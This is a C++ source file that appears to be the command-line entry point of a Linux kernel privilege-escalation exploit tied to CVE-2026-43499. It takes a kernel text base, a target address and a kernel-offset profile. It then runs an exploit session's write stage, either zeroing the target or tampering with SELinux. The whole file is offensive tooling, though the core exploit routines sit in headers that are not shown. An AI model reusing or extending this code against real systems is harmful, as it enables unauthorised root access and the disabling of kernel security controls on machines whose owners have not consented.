#include "common.h"

#include "profile/entry.h"
#include "session/backend/cve_2026_43499_backend.hpp"
#include "support/fatal_error.hpp"

#include <array>
#include <cstdlib>
#include <string_view>

using namespace lsprivilege;

namespace {
    bool parse_hex_u64(const char *arg, uint64_t *out) {
        if (!arg || !arg[0] || arg[0] == '-') return false;
        errno = 0;
        char *end = nullptr;
        const unsigned long long parsed = strtoull(arg, &end, 16);
        if (errno != 0 || !end || *end != '\0') return false;
        *out = static_cast<uint64_t>(parsed);
        return true;
    }
}

int main(int argc, char **argv) {
    try {
        /* Usage:
         *   5 args: <text_hex> <nominal_hex_addr> <zero|selinux> <profile_path>
         *   4 args: <nominal_hex_addr> <zero|selinux> <profile_path>
         * The 4-argument form omits _text and is valid for DirectMap profiles. */
        if (argc != 4 && argc != 5) {
            pr_error("usage: %s [text_hex] <nominal_hex_addr> <zero|selinux> "
                     "<profile_path>\n", argv[0]);
            return 1;
        }

        int arg_index = 1;
        uint64_t text_base = 0;
        if (argc == 5) {
            if (!parse_hex_u64(argv[arg_index++], &text_base)) {
                pr_error("invalid kernel text base: %s\n", argv[1]);
                return 1;
            }
        }

        uint64_t nominal_addr = 0;
        if (!parse_hex_u64(argv[arg_index++], &nominal_addr) || nominal_addr == 0) {
            pr_error("invalid nominal address: %s\n", argv[arg_index - 1]);
            return 1;
        }

        const std::string_view mode(argv[arg_index++]);
        bool leaf = true;
        if (mode == "zero") {
            leaf = true;
        } else if (mode == "selinux") {
            leaf = false;
        } else {
            pr_error("unknown write mode: %s (expected zero or selinux)\n",
                     argv[arg_index - 1]);
            return 1;
        }

        const char *profile_path = argv[arg_index];
        profile::kernel_offsets decoded = {};
        std::array<char, 256> release_buf{};
        binary_profile::component_ids ids{};
        if (profile_entry::read_priv1_file(profile_path, &decoded, release_buf.data(),
                                           release_buf.size(), &ids) != 0) {
            pr_error("cannot load profile: %s\n", profile_path);
            return 1;
        }
        if (decoded.route_kind() != profile::RouteKind::MulticastWaiter) {
            pr_error("profile route is not multicast_waiter\n");
            return 1;
        }

        auto &runtime = config::runtime_config_snapshot();
        runtime.write.enabled = true;
        runtime.write.image_addr = nominal_addr;
        runtime.write.kernel_text_base = text_base;
        runtime.write.leaf = leaf;

        auto &session = session::g_exploit_session;
        const session::StageResult result =
                session::backend::Cve2026_43499Policy::run_write(session, decoded);
        return result == session::StageResult::Failed ? 1 : 0;
    } catch (const FatalError &) {
        return 1;
    }
}
